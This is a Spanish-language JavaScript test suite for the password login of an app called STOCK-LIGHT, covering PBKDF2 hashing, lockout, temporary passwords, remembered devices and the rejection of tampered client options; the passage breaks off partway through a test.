/**
 * STOCK-LIGHT — Test Suite T-087: Entrar con usuario y contraseña desde cualquier dispositivo
 *
 * Verifica los 15 puntos de aceptación de docs/tickets/T-087-usuario-y-contrasena.md
 * más la integración de «Leer hoja» (T-088) con el acceso nuevo y reintento por dispositivo.
 * Todos los datos, usuarios, contraseñas y tokens son ficticios (D-015).
 *
 * Ejecutable: node test/t087_usuario_contrasena.test.js
 */
'use strict';

const assert = require('assert');
const crypto = require('crypto');
const fs = require('fs');
const path = require('path');
const vm = require('vm');

const codigo = require('../src/Código');
const claveSegura = require('../src/ClaveSegura');
const {
  ServicioAcceso,
  PERMISOS_API,
  _sha256Hex_
} = require('../src/Seguridad');
const { ConfiguracionService } = require('../src/ConfiguracionService');
const { crearEntorno } = require('./helpers/mockSheets');

const ROOT_DIR = path.resolve(__dirname, '..');
const SRC_DIR = path.join(ROOT_DIR, 'src');
const URL_APP_TEST = 'https://script.google.com/macros/s/AKfycb_FICTICIO_T087/exec';

let passed = 0;
let failed = 0;

function runTest(nombre, fn) {
  try {
    fn();
    console.log(`  ✅ [PASS] ${nombre}`);
    passed++;
  } catch (err) {
    console.error(`  ❌ [FAIL] ${nombre}`);
    console.error(`     ${err.stack || err.message}`);
    failed++;
  }
}

async function runAsyncTest(nombre, fn) {
  try {
    await fn();
    console.log(`  ✅ [PASS] ${nombre}`);
    passed++;
  } catch (err) {
    console.error(`  ❌ [FAIL] ${nombre}`);
    console.error(`     ${err.stack || err.message}`);
    failed++;
  }
}

// ---------------------------------------------------------------------------
// Dobles de entorno (reloj, caché, propiedades, bloqueo, aleatoriedad)
// ---------------------------------------------------------------------------

function crearReloj(inicio = new Date().toISOString()) {
  let ms = Date.parse(inicio);
  return {
    ahora: () => new Date(ms),
    avanzarSegundos: (s) => { ms += Number(s) * 1000; },
    avanzarMinutos: (m) => { ms += Number(m) * 60 * 1000; },
    avanzarHoras: (h) => { ms += Number(h) * 3600 * 1000; },
    avanzarDias: (d) => { ms += Number(d) * 24 * 3600 * 1000; }
  };
}

function crearCache(reloj) {
  const mapa = new Map();
  return {
    mapa,
    get(clave) {
      const e = mapa.get(clave);
      if (!e) return null;
      if (e.expira <= reloj.ahora().getTime()) {
        mapa.delete(clave);
        return null;
      }
      return e.valor;
    },
    put(clave, valor, ttlSeg) {
      mapa.set(clave, {
        valor: String(valor),
        expira: reloj.ahora().getTime() + Number(ttlSeg || 0) * 1000
      });
    },
    remove(clave) {
      mapa.delete(clave);
    }
  };
}

function crearProps(inicial = {}) {
  const store = Object.assign({ URL_APP: URL_APP_TEST }, inicial);
  return {
    store,
    getProperty(k) {
      return Object.prototype.hasOwnProperty.call(store, k) ? store[k] : null;
    },
    setProperty(k, v) {
      store[k] = String(v);
    },
    deleteProperty(k) {
      delete store[k];
    }
  };
}

function crearAleatorio() {
  let n = 0;
  return function () {
    n += 1;
    return `00000000-0000-4000-8000-${String(n).padStart(12, '0')}`;
  };
}

function crearLock() {
  let adquiridos = 0;
  return {
    waitLock() { adquiridos += 1; return true; },
    releaseLock() {},
    veces: () => adquiridos
  };
}

function sesionPropietario() {
  return {
    getActiveUser: () => ({ getEmail: () => 'dueno@ejemplo.test' }),
    getEffectiveUser: () => ({ getEmail: () => 'dueno@ejemplo.test' })
  };
}

function sesionAnonima() {
  return {
    getActiveUser: () => ({ getEmail: () => '' }),
    getEffectiveUser: () => ({ getEmail: () => 'dueno@ejemplo.test' })
  };
}

function crearLab(opts = {}) {
  const entorno = crearEntorno();
  const reloj = opts.reloj || crearReloj();
  const cache = opts.cache || crearCache(reloj);
  const props = opts.props || crearProps(opts.propsInicial || {});
  const lock = opts.lock || crearLock();
  const random = opts.random || crearAleatorio();
  let hashesCalculados = 0;
  const onHashCalculado = () => { hashesCalculados += 1; };

  const opcionesServicio = {
    repository: entorno.repo,
    cache,
    clock: reloj.ahora,
    random,
    lock,
    propertiesService: props,
    onHashCalculado
  };
  const servicio = new ServicioAcceso(opcionesServicio);

  return {
    entorno,
    reloj,
    cache,
    props,
    lock,
    random,
    servicio,
    opcionesServicio,
    hashesCalculados: () => hashesCalculados,
    resetHashes: () => { hashesCalculados = 0; }
  };
}

function instalarGlobals(lab) {
  const prev = {
    SheetsRepository: global.SheetsRepository,
    CacheService: global.CacheService,
    PropertiesService: global.PropertiesService,
    LockService: global.LockService,
    ScriptApp: global.ScriptApp,
    Logger: global.Logger
  };
  const logs = [];
  global.SheetsRepository = function () { return lab.entorno.repo; };
  global.CacheService = { getScriptCache: () => lab.cache };
  global.PropertiesService = { getScriptProperties: () => lab.props };
  global.LockService = { getScriptLock: () => lab.lock };
  global.ScriptApp = { getService: () => ({ getUrl: () => URL_APP_TEST }) };
  global.Logger = { log: (m) => logs.push(String(m)) };

  return {
    logs,
    restaurar() {
      for (const k of Object.keys(prev)) {
        if (prev[k] === undefined) delete global[k];
        else global[k] = prev[k];
      }
    }
  };
}

/**
 * Monta src/Index.html en un DOM mínimo en vm para probar el cliente real.
 */
function montarIndexCliente(opts = {}) {
  const html = fs.readFileSync(path.join(SRC_DIR, 'Index.html'), 'utf8');
  const scriptMatch = html.match(/<script>([\s\S]*?)<\/script>/);
  assert.ok(scriptMatch, 'No se encontró <script> en src/Index.html');
  const codigoScript = scriptMatch[1];

  const storageData = Object.assign({}, opts.localStorage || {});
  const setItemCalls = [];
  const localStorageMock = {
    get length() { return Object.keys(storageData).length; },
    key(i) { return Object.keys(storageData)[i] || null; },
    getItem(k) { return Object.prototype.hasOwnProperty.call(storageData, k) ? storageData[k] : null; },
    setItem(k, v) {
      setItemCalls.push({ key: String(k), value: String(v) });
      storageData[String(k)] = String(v);
    },
    removeItem(k) { delete storageData[String(k)]; }
  };

  function crearEl(id, attrs = {}) {
    const classes = new Set(attrs.clases || []);
    const listeners = {};
    const attributes = Object.assign({}, attrs.attrs || {});
    return {
      id,
      type: attrs.type || 'text',
      value: attrs.value || '',
      checked: Boolean(attrs.checked),
      style: { display: '' },
      textContent: '',
      innerHTML: '',
      disabled: false,
      title: '',
      classList: {
        add(c) { classes.add(c); },
        remove(c) { classes.delete(c); },
        toggle(c, force) {
          if (force === undefined) { if (classes.has(c)) classes.delete(c); else classes.add(c); }
          else if (force) classes.add(c); else classes.delete(c);
        },
        contains(c) { return classes.has(c); }
      },
      getAttribute(n) { return Object.prototype.hasOwnProperty.call(attributes, n) ? attributes[n] : null; },
      setAttribute(n, v) { attributes[n] = String(v); },
      focus() {},
      addEventListener(ev, fn) {
        if (!listeners[ev]) listeners[ev] = [];
        listeners[ev].push(fn);
      },
      click() { (listeners.click || []).forEach(fn => fn({ target: this, preventDefault() {} })); },
      submit() { (listeners.submit || []).forEach(fn => fn({ target: this, preventDefault() {} })); }
    };
  }

  const elementos = {
    pantallaEntrada: crearEl('pantallaEntrada', {
      attrs: { 'data-enlace-antiguo': opts.enlaceAntiguo ? '1' : '0' }
    }),
    entradaTitulo: crearEl('entradaTitulo'),
    entradaTexto: crearEl('entradaTexto'),
    entradaAvisoEnlaceAntiguo: crearEl('entradaAvisoEnlaceAntiguo', { clases: ['entrada-oculta'] }),
    formEntrada: crearEl('formEntrada'),
    entradaUsuario: crearEl('entradaUsuario'),
    entradaClave: crearEl('entradaClave', { type: 'password' }),
    btnVerClave: crearEl('btnVerClave'),
    entradaRecordar: crearEl('entradaRecordar', { type: 'checkbox', checked: false }),
    btnEntradaConfirmar: crearEl('btnEntradaConfirmar'),
    formEstrenar: crearEl('formEstrenar', { clases: ['entrada-oculta'] }),
    estrenarClaveNueva: crearEl('estrenarClaveNueva', { type: 'password' }),
    estrenarClaveRepite: crearEl('estrenarClaveRepite', { type: 'password' }),
    btnVerEstrenarNueva: crearEl('btnVerEstrenarNueva'),
    btnVerEstrenarRepite: crearEl('btnVerEstrenarRepite'),
    btnEstrenarConfirmar: crearEl('btnEstrenarConfirmar'),
    btnVolverEntrada: crearEl('btnVolverEntrada'),
    entradaError: crearEl('entradaError'),
    entradaAvisoAlmacen: crearEl('entradaAvisoAlmacen', { clases: ['entrada-oculta'] }),
    app: crearEl('app'),
    lblUsuario: crearEl('lblUsuario'),
    lblUsuarioAvatar: crearEl('lblUsuarioAvatar'),
    lblUsuarioAvatarMob: crearEl('lblUsuarioAvatarMob'),
    btnSalir: crearEl('btnSalir'),
    btnSalirMob: crearEl('btnSalirMob'),
    btnCambiarMiClaveDesk: crearEl('btnCambiarMiClaveDesk'),
    btnCambiarMiClaveMob: crearEl('btnCambiarMiClaveMob')
  };

  let urlReemplazada = '';
  const llamadas = [];
  const winMock = {
    localStorage: opts.localStorageMock || localStorageMock,
    location: {
      href: opts.urlInicial || URL_APP_TEST,
      search: opts.searchInicial || ''
    },
    history: {
      replaceState(_st, _t, nuevaUrl) { urlReemplazada = String(nuevaUrl || ''); }
    },
    SLApp: {
      rol: null,
      cargas: 0,
      aplicarRol(r) { this.rol = r; },
      cargarInicio() { this.cargas += 1; }
    },
    localApiBridge(fnName, args, resolve, reject) {
      llamadas.push({ fnName, args });
      if (typeof opts.onApi === 'function') {
        opts.onApi(fnName, args, resolve, reject);
      } else {
        resolve({ ok: false });
      }
    }
  };

  const docMock = {
    readyState: 'complete',
    title: 'Stock Light',
    body: crearEl('body'),
    getElementById(id) { return elementos[id] || null; },
    querySelectorAll() { return []; },
    querySelector() { return null; },
    addEventListener() {}
  };

  const sandbox = {
    window: winMock,
    document: docMock,
    navigator: { userAgent: 'Mozilla/5.0 (Windows NT 10.0)' },
    URL,
    URLSearchParams,
    console,
    Promise,
    Date,
    Number,
    String,
    Boolean,
    Object,
    Array,
    JSON,
    Math,
    Error
  };

  vm.runInNewContext(codigoScript, sandbox);

  return {
    html,
    codigoScript,
    elementos,
    storageData,
    setItemCalls,
    llamadas,
    winMock,
    urlReemplazada: () => urlReemplazada
  };
}

function flush() {
  return new Promise(r => setImmediate(r));
}

async function main() {
  console.log('\n================================================================');
  console.log(' TEST SUITE T-087 — USUARIO, CONTRASEÑA Y DISPOSITIVOS');
  console.log('================================================================\n');

  // -------------------------------------------------------------------------
  // Aceptación 1: PBKDF2-HMAC-SHA256 contra crypto.pbkdf2Sync
  // -------------------------------------------------------------------------
  runTest('1. PBKDF2-HMAC-SHA256: vectores oficiales + 200 casos aleatorios (tildes, ñ, emojis, >64 bytes) y tiempo medido', () => {
    // Vectores oficiales RFC 6070 / NIST para PBKDF2-HMAC-SHA256
    const vectores = [
      { pass: 'password', salt: 'salt', iters: 1, dkLen: 32, esperado: '120fb6cffcf8b32c43e7225256c4f837a86548c92ccc35480805987cb70be17b' },
      { pass: 'password', salt: 'salt', iters: 2, dkLen: 32, esperado: 'ae4d0c95af6b46d32d0adff928f06dd02a303f8ef3c251dfd6e2d85a95474c43' },
      { pass: 'password', salt: 'salt', iters: 4096, dkLen: 32, esperado: 'c5e478d59288c841aa530db6845c4c8d962893a001ce4e11a4963873aa98134a' }
    ];
    for (const v of vectores) {
      const real = claveSegura.pbkdf2Sha256Hex_(v.pass, v.salt, v.iters, v.dkLen);
      assert.strictEqual(real, v.esperado, `Vector oficial fallido (iters=${v.iters})`);
      assert.strictEqual(real, crypto.pbkdf2Sync(v.pass, v.salt, v.iters, v.dkLen, 'sha256').toString('hex'));
    }

    // 200 casos al azar con ASCII, tildes, ñ, emojis y contraseñas > 64 bytes
    const especiales = ['áéíóú', 'ñÑüÜ', '🍅📦🔑', '€$@#%', 'A'.repeat(80), 'contraseña-larga-🍅-'.repeat(5)];
    for (let i = 0; i < 200; i++) {
      const extra = especiales[i % especiales.length];
      const pass = (i % 5 === 0 ? extra : '') + crypto.randomBytes((i % 70) + 1).toString('base64') + (i % 3 === 0 ? extra : '');
      const salt = crypto.randomBytes((i % 24) + 8).toString('hex') + (i % 7 === 0 ? 'ñ🍅' : '');
      const iters = (i % 4 === 0) ? 10 : ((i % 4 === 1) ? 1 : 5);
      const dkLen = (i % 10 === 0) ? 48 : 32;
      const nuestro = claveSegura.pbkdf2Sha256Hex_(pass, salt, iters, dkLen);
      const nodo = crypto.pbkdf2Sync(pass, salt, iters, dkLen, 'sha256').toString('hex');
      assert.strictEqual(nuestro, nodo, `Fallo en caso aleatorio #${i}`);
    }

    // Medir 30.000 vueltas
    const t0 = Date.now();
    const h30k = claveSegura.pbkdf2Sha256Hex_('clave-prueba-t087', '0123456789abcdef0123456789abcdef', 30000, 32);
    const ms = Date.now() - t0;
    const ref30k = crypto.pbkdf2Sync('clave-prueba-t087', '0123456789abcdef0123456789abcdef', 30000, 32, 'sha256').toString('hex');
    assert.strictEqual(h30k, ref30k);
    console.log(`     [info] PBKDF2-HMAC-SHA256 30.000 vueltas en Node: ${ms} ms`);
  });

  // -------------------------------------------------------------------------
  // Aceptación 2: Entrar con usuario normalizado y contraseña sensible a mayúsculas
  // -------------------------------------------------------------------------
  runTest('2. Entrar: normaliza mayúsculas/espacios/tildes en usuario; contraseña distingue mayúsculas; falta de CLAVE_SECRETO_APP no crea otro', () => {
    const lab = crearLab();
    const alta = lab.servicio.crearUsuarioConClave('Juan Alberto', 'Juan.Alberto', 'ADMIN');
    assert.strictEqual(alta.usuario, 'juan.alberto');

    // Estrenar con contraseña sensible a mayúsculas
    const estreno = lab.servicio.estrenarClave('  Juán.Albérto  ', alta.clave_temporal, 'ClaveFicticia2026!', false, 'PC');
    assert.ok(estreno.sesion);
    assert.strictEqual(estreno.nombre, 'Juan Alberto');

    // Entrar con mayúsculas/espacios en usuario y contraseña exacta -> OK
    const ok = lab.servicio.entrarConClave(' JUAN.ALBERTO ', 'ClaveFicticia2026!', false, 'PC');
    assert.ok(ok.sesion);

    // Contraseña con distinta capitalización -> CREDENCIALES_INVALIDAS
    const bad = codigo.apiEntrarConClave('juan.alberto', 'claveficticia2026!', false, 'PC', lab.opcionesServicio);
    assert.deepStrictEqual(bad, { success: false, errorCode: 'CREDENCIALES_INVALIDAS' });

    // Si falta CLAVE_SECRETO_APP y ya hay contraseñas guardadas -> error sin crear otro secreto
    const secretoAnterior = lab.props.getProperty('CLAVE_SECRETO_APP');
    assert.ok(secretoAnterior && secretoAnterior.length >= 32);
    lab.props.deleteProperty('CLAVE_SECRETO_APP');
    const sinSecreto = codigo.apiEntrarConClave('juan.alberto', 'ClaveFicticia2026!', false, 'PC', lab.opcionesServicio);
    assert.deepStrictEqual(sinSecreto, { success: false, errorCode: 'ERROR_SERVIDOR' });
    assert.strictEqual(lab.props.getProperty('CLAVE_SECRETO_APP'), null, 'No debe crear otro secreto si ya hay contraseñas');
  });

  // -------------------------------------------------------------------------
  // Aceptación 3: No se distingue un usuario que existe (intentos 1 a 6, con hash)
  // -------------------------------------------------------------------------
  runTest('3. No se distingue inexistente, desactivado, sin contraseña y contraseña mala del intento 1 al 6; en todos calcula hash', () => {
    const lab = crearLab();
    // 1) Activo con contraseña definitiva
    const uActivo = lab.servicio.crearUsuarioConClave('Activo Uno', 'activo.uno', 'ENCARGADO');
    lab.servicio.estrenarClave('activo.uno', uActivo.clave_temporal, 'MiClaveSegura2026', false, 'PC');
    // 2) Desactivado (con otro ADMIN para poder desactivar)
    lab.servicio.crearUsuarioConClave('Admin Jefe', 'admin.jefe', 'ADMIN');
    const uInactivo = lab.servicio.crearUsuarioConClave('Inactivo Uno', 'inactivo.uno', 'CONSULTA');
    lab.servicio.desactivarUsuario(uInactivo.id_usuario);
    // 3) Sin contraseña (usuario antiguo solo enlace/PIN)
    lab.servicio.crearUsuario('Sin Clave', 'CONSULTA');
    const listaU = lab.entorno.repo.getUsuarios();
    const uSinClave = listaU.find(u => u.nombre === 'Sin Clave');
    uSinClave.usuario = 'sin.clave';
    lab.entorno.repo.saveUsuarios(listaU);

    const casos = ['no.existe.jamás', 'inactivo.uno', 'sin.clave', 'activo.uno'];
    const resultadosPorCaso = {};

    for (const usr of casos) {
      resultadosPorCaso[usr] = [];
      for (let intento = 1; intento <= 6; intento++) {
        lab.resetHashes();
        const res = codigo.apiEntrarConClave(usr, 'ClaveErronea999', false, 'PC', lab.opcionesServicio);
        assert.strictEqual(lab.hashesCalculados(), 1, `Debe calcular hash en ${usr} intento ${intento}`);
        resultadosPorCaso[usr].push(res);
      }
    }

    const base = resultadosPorCaso['activo.uno'];
    for (const usr of casos) {
      assert.deepStrictEqual(resultadosPorCaso[usr], base, `Respuesta distinta para ${usr} frente a contraseña mala`);
    }
    for (let i = 0; i < 4; i++) {
      assert.deepStrictEqual(base[i], { success: false, errorCode: 'CREDENCIALES_INVALIDAS' });
    }
    assert.strictEqual(base[4].errorCode, 'BLOQUEADO');
    assert.strictEqual(base[5].errorCode, 'BLOQUEADO');
    assert.strictEqual(base[4].hasta, base[5].hasta);
  });

  // -------------------------------------------------------------------------
  // Aceptación 4: Bloqueo, dispositivo durante bloqueo y 0 escrituras en USUARIOS
  // -------------------------------------------------------------------------
  runTest('4. Bloqueo al 5º fallo, 15 min, dispositivo entra durante bloqueo y los fallos no escriben en USUARIOS ni suben SESIONES_VERSION', () => {
    const lab = crearLab();
    const alta = lab.servicio.crearUsuarioConClave('Lucia Demo', 'lucia.demo', 'ENCARGADO');
    const est = lab.servicio.estrenarClave('lucia.demo', alta.clave_temporal, 'ClaveLucia2026!', true, 'Móvil');
    const tokenDisp = est.dispositivo;
    assert.ok(tokenDisp && tokenDisp.length === 64);

    const verAntes = lab.servicio._leerSesionesVersion_();
    let escriturasUsuarios = 0;
    const origSaveUsuarios = lab.entorno.repo.saveUsuarios.bind(lab.entorno.repo);
    lab.entorno.repo.saveUsuarios = (u) => {
      escriturasUsuarios += 1;
      return origSaveUsuarios(u);
    };

    for (let i = 1; i <= 4; i++) {
      const r = codigo.apiEntrarConClave('lucia.demo', 'MalaClave123', false, 'PC', lab.opcionesServicio);
      assert.strictEqual(r.errorCode, 'CREDENCIALES_INVALIDAS');
    }
    const r5 = codigo.apiEntrarConClave('lucia.demo', 'MalaClave123', false, 'PC', lab.opcionesServicio);
    assert.strictEqual(r5.errorCode, 'BLOQUEADO');
    assert.strictEqual(escriturasUsuarios, 0, 'Ningún fallo puede escribir en USUARIOS');
    assert.strictEqual(lab.servicio._leerSesionesVersion_(), verAntes, 'Ningún fallo puede subir SESIONES_VERSION');

    // Con la contraseña buena sigue bloqueada
    const rBuenaBloq = codigo.apiEntrarConClave('lucia.demo', 'ClaveLucia2026!', false, 'PC', lab.opcionesServicio);
    assert.strictEqual(rBuenaBloq.errorCode, 'BLOQUEADO');

    // Pero el dispositivo recordado SIGUE entrando durante el bloqueo
    const rDisp = codigo.apiEntrarConDispositivo(tokenDisp, lab.opcionesServicio);
    assert.ok(rDisp.sesion, 'El dispositivo recordado debe entrar aunque la cuenta esté bloqueada');
    assert.strictEqual(rDisp.nombre, 'Lucia Demo');

    // A los 14 min sigue bloqueada; a los 16 min entra con contraseña
    lab.reloj.avanzarMinutos(14);
    assert.strictEqual(
      codigo.apiEntrarConClave('lucia.demo', 'ClaveLucia2026!', false, 'PC', lab.opcionesServicio).errorCode,
      'BLOQUEADO'
    );
    lab.reloj.avanzarMinutos(2);
    const rDespues = codigo.apiEntrarConClave('lucia.demo', 'ClaveLucia2026!', false, 'PC', lab.opcionesServicio);
    assert.ok(rDespues.sesion, 'Pasados 15 minutos debe poder entrar');
  });

  // -------------------------------------------------------------------------
  // Aceptación 5: Opciones hostiles en las 7 funciones de entrada
  // -------------------------------------------------------------------------
  runTest('5. Opciones hostiles descartadas en las 7 funciones de entrada (último argumento y argumento extra)', () => {
    const lab = crearLab();
    const uLegacy = lab.servicio.crearUsuario('Legacy Uno', 'CONSULTA');
    const tokLegacy = uLegacy.enlace.split('k=')[1];
    lab.servicio.establecerPin(tokLegacy, '1234');

    const uNuevo = lab.servicio.crearUsuarioConClave('Nuevo Uno', 'nuevo.uno', 'ENCARGADO');
    const estNuevo = lab.servicio.estrenarClave('nuevo.uno', uNuevo.clave_temporal, 'ClaveNueva2026!', true, 'PC');

    const hostiles = [
      { intentosMaximos: 1e6 },
      { bloqueoMinutos: 0.001 },
      { sessionTtlSeconds: 1e9 },
      { clock: 'x' },
      { repository: {} },
      { cache: {} }
    ];

    // 5.1 apiEntrar con intentosMaximos: 1e6 DEBE bloquear al 5º fallo (fallaba en main)
    for (let i = 1; i <= 5; i++) {
      const r = codigo.apiEntrar(tokLegacy, '0000', Object.assign({}, lab.opcionesServicio, { intentosMaximos: 1e6, bloqueoMinutos: 0.001 }));
      if (i < 5) assert.strictEqual(r.errorCode, 'PIN_INCORRECTO');
      else assert.strictEqual(r.errorCode, 'BLOQUEADO', 'apiEntrar no puede aceptar intentosMaximos del navegador');
    }
    // Con bloqueoMinutos: 0.001 hostil, a los 5 segundos sigue bloqueado
    lab.reloj.avanzarSegundos(5);
    assert.strictEqual(
      codigo.apiEntrar(tokLegacy, '1234', Object.assign({}, lab.opcionesServicio, { bloqueoMinutos: 0.001 })).errorCode,
      'BLOQUEADO'
    );

    // 5.2 Las 7 funciones con cada payload hostil (como último arg y como arg extra) usando globals
    const g = instalarGlobals(lab);
    try {
      for (const h of hostiles) {
        assert.strictEqual(codigo.apiEntrar('tok-invalido', '0000', h).errorCode, 'ENLACE_NO_VALIDO');
        assert.strictEqual(codigo.apiEntrar('tok-invalido', '0000', {}, h).errorCode, 'ENLACE_NO_VALIDO');

        assert.strictEqual(codigo.apiEstablecerPin('tok-invalido', '1234', h).errorCode, 'ENLACE_NO_VALIDO');
        assert.strictEqual(codigo.apiEstablecerPin('tok-invalido', '1234', {}, h).errorCode, 'ENLACE_NO_VALIDO');

        assert.deepStrictEqual(codigo.apiComprobarSesion('ses-falsa', h), { ok: false });
        assert.deepStrictEqual(codigo.apiComprobarSesion('ses-falsa', {}, h), { ok: false });

        assert.deepStrictEqual(codigo.apiSalir('ses-falsa', h), { success: true });
        assert.deepStrictEqual(codigo.apiSalir('ses-falsa', '', h), { success: true });

        assert.strictEqual(codigo.apiEntrarConDispositivo('disp-falso', h).errorCode, 'DISPOSITIVO_NO_VALIDO');
        assert.strictEqual(codigo.apiEntrarConDispositivo('disp-falso', {}, h).errorCode, 'DISPOSITIVO_NO_VALIDO');

        const rClave = codigo.apiEntrarConClave('fantasma.' + Object.keys(h)[0], 'MalaClave123', false, 'PC', h);
        assert.strictEqual(rClave.errorCode, 'CREDENCIALES_INVALIDAS');
        const rClaveExtra = codigo.apiEntrarConClave('fantasma2.' + Object.keys(h)[0], 'MalaClave123', false, 'PC', {}, h);
        assert.strictEqual(rClaveExtra.errorCode, 'CREDENCIALES_INVALIDAS');

        const rEst = codigo.apiEstrenarClave('fantasma3.' + Object.keys(h)[0], 'aaaa-bbbb-cccc', 'OtraClave2026!', false, 'PC', h);
        assert.strictEqual(rEst.errorCode, 'CREDENCIALES_INVALIDAS');
        const rEstExtra = codigo.apiEstrenarClave('fantasma4.' + Object.keys(h)[0], 'aaaa-bbbb-cccc', 'OtraClave2026!', false, 'PC', {}, h);
        assert.strictEqual(rEstExtra.errorCode, 'CREDENCIALES_INVALIDAS');
      }
      // Verificar que sessionTtlSeconds: 1e9 no alarga la sesión del dispositivo válido
      const sesDisp = codigo.apiEntrarConDispositivo(estNuevo.dispositivo, { sessionTtlSeconds: 1e9 });
      assert.ok(sesDisp.sesion);
      lab.reloj.avanzarHoras(6);
      lab.reloj.avanzarMinutos(1);
      assert.deepStrictEqual(codigo.apiComprobarSesion(sesDisp.sesion), { ok: false });
    } finally {
      g.restaurar();
    }
  });

  // -------------------------------------------------------------------------
  // Aceptación 6: Contraseña provisional
  // -------------------------------------------------------------------------
  runTest('6. Provisional: no abre sesión, caduca a las 72 h, estrenada no vuelve a valer y apiEstrenarClave bloquea', () => {
    const lab = crearLab();
    const u1 = lab.servicio.crearUsuarioConClave('Temp Uno', 'temp.uno', 'ENCARGADO');
    assert.ok(/^[a-z0-9]{4}-[a-z0-9]{4}-[a-z0-9]{4}$/.test(u1.clave_temporal), 'Formato xxxx-xxxx-xxxx');
    assert.ok(!/[01ilo]/i.test(u1.clave_temporal), 'Sin caracteres ambiguos 0/O/1/l/I');

    // Con provisional correcta -> CAMBIAR_CLAVE sin sesión
    const rCambiar = codigo.apiEntrarConClave('temp.uno', u1.clave_temporal, false, 'PC', lab.opcionesServicio);
    assert.deepStrictEqual(rCambiar, { success: false, errorCode: 'CAMBIAR_CLAVE' });

    // No se puede poner la misma provisional ni una débil
    const rIgual = codigo.apiEstrenarClave('temp.uno', u1.clave_temporal, u1.clave_temporal, false, 'PC', lab.opcionesServicio);
    assert.deepStrictEqual(rIgual, { success: false, errorCode: 'CLAVE_DEBIL' });
    const rDebil = codigo.apiEstrenarClave('temp.uno', u1.clave_temporal, '12345678', false, 'PC', lab.opcionesServicio);
    assert.deepStrictEqual(rDebil, { success: false, errorCode: 'CLAVE_DEBIL' });
    const rConUsuario = codigo.apiEstrenarClave('temp.uno', u1.clave_temporal, 'xxtemp.unoxx', false, 'PC', lab.opcionesServicio);
    assert.deepStrictEqual(rConUsuario, { success: false, errorCode: 'CLAVE_DEBIL' });

    // Estrenar correctamente -> abre sesión y la provisional deja de valer
    const rEstreno = codigo.apiEstrenarClave('temp.uno', u1.clave_temporal, 'MiClaveDefinitiva99', false, 'PC', lab.opcionesServicio);
    assert.ok(rEstreno.sesion);
    const rReuso = codigo.apiEstrenarClave('temp.uno', u1.clave_temporal, 'OtraClaveDefinitiva88', false, 'PC', lab.opcionesServicio);
    assert.deepStrictEqual(rReuso, { success: false, errorCode: 'CREDENCIALES_INVALIDAS' });

    // Caducidad a las 72 h (solo si la provisional era correcta)
    const u2 = lab.servicio.crearUsuarioConClave('Temp Dos', 'temp.dos', 'CONSULTA');
    lab.reloj.avanzarHoras(72);
    lab.reloj.avanzarMinutos(1);
    const rMalaCad = codigo.apiEntrarConClave('temp.dos', 'provisional-mala', false, 'PC', lab.opcionesServicio);
    assert.deepStrictEqual(rMalaCad, { success: false, errorCode: 'CREDENCIALES_INVALIDAS' });
    const rCad = codigo.apiEntrarConClave('temp.dos', u2.clave_temporal, false, 'PC', lab.opcionesServicio);
    assert.deepStrictEqual(rCad, { success: false, errorCode: 'CLAVE_CADUCADA' });

    // apiEstrenarClave también bloquea al 5º fallo
    const u3 = lab.servicio.crearUsuarioConClave('Temp Tres', 'temp.tres', 'CONSULTA');
    for (let i = 1; i <= 4; i++) {
      const f = codigo.apiEstrenarClave('temp.tres', 'xxxx-xxxx-xxxx', 'NuevaClaveValida77', false, 'PC', lab.opcionesServicio);
      assert.strictEqual(f.errorCode, 'CREDENCIALES_INVALIDAS');
    }
    const f5 = codigo.apiEstrenarClave('temp.tres', 'xxxx-xxxx-xxxx', 'NuevaClaveValida77', false, 'PC', lab.opcionesServicio);
    assert.strictEqual(f5.errorCode, 'BLOQUEADO');
    assert.strictEqual(
      codigo.apiEstrenarClave('temp.tres', u3.clave_temporal, 'NuevaClaveValida77', false, 'PC', lab.opcionesServicio).errorCode,
      'BLOQUEADO'
    );
  });

  // -------------------------------------------------------------------------
  // Aceptación 7: Dispositivos recordados
  // -------------------------------------------------------------------------
  runTest('7. Dispositivo: solo hash en hoja, caduca a los 30 días, se revoca al salir/cambiar/restablecer/cerrar/desactivar y tope de 10', () => {
    const lab = crearLab();
    lab.servicio.crearUsuarioConClave('Admin Fijo', 'admin.fijo', 'ADMIN');
    const alta = lab.servicio.crearUsuarioConClave('Marta Demo', 'marta.demo', 'ENCARGADO');
    const est = lab.servicio.estrenarClave('marta.demo', alta.clave_temporal, 'ClaveMarta2026!', true, 'Móvil Marta');
    const tok1 = est.dispositivo;

    // Solo hash en DISPOSITIVOS
    const dispRows = lab.entorno.repo.getDispositivos();
    assert.strictEqual(dispRows.length, 1);
    assert.strictEqual(dispRows[0].token_hash, _sha256Hex_(tok1));
    assert.notStrictEqual(dispRows[0].token_hash, tok1);

    // ultimo_uso se escribe como mucho una vez al día
    let escriturasDisp = 0;
    const origSaveDisp = lab.entorno.repo.saveDispositivos.bind(lab.entorno.repo);
    lab.entorno.repo.saveDispositivos = (d) => { escriturasDisp += 1; return origSaveDisp(d); };
    assert.ok(codigo.apiEntrarConDispositivo(tok1, lab.opcionesServicio).sesion);
    assert.strictEqual(escriturasDisp, 0, 'Mismo día no reescribe ultimo_uso');
    lab.reloj.avanzarDias(1);
    assert.ok(codigo.apiEntrarConDispositivo(tok1, lab.opcionesServicio).sesion);
    assert.strictEqual(escriturasDisp, 1, 'Al día siguiente sí actualiza ultimo_uso');
    lab.entorno.repo.saveDispositivos = origSaveDisp;

    // Caduca a los 30 días exactos (sin renovarse aunque se haya usado)
    lab.reloj.avanzarDias(29);
    lab.reloj.avanzarMinutos(1);
    assert.deepStrictEqual(
      codigo.apiEntrarConDispositivo(tok1, lab.opcionesServicio),
      { success: false, errorCode: 'DISPOSITIVO_NO_VALIDO' }
    );

    // Salir revoca ese dispositivo
    const r2 = lab.servicio.entrarConClave('marta.demo', 'ClaveMarta2026!', true, 'PC');
    codigo.apiSalir(r2.sesion, r2.dispositivo, lab.opcionesServicio);
    assert.strictEqual(codigo.apiEntrarConDispositivo(r2.dispositivo, lab.opcionesServicio).errorCode, 'DISPOSITIVO_NO_VALIDO');

    // Cambiar contraseña anula dispositivos
    const r3 = lab.servicio.entrarConClave('marta.demo', 'ClaveMarta2026!', true, 'PC2');
    lab.servicio.cambiarMiClave(alta.id_usuario, 'ClaveMarta2026!', 'ClaveMartaNueva2026!');
    assert.strictEqual(codigo.apiEntrarConDispositivo(r3.dispositivo, lab.opcionesServicio).errorCode, 'DISPOSITIVO_NO_VALIDO');

    // Cerrar sesiones anula dispositivos
    const r4 = lab.servicio.entrarConClave('marta.demo', 'ClaveMartaNueva2026!', true, 'PC3');
    lab.servicio.cerrarSesionesUsuario(alta.id_usuario);
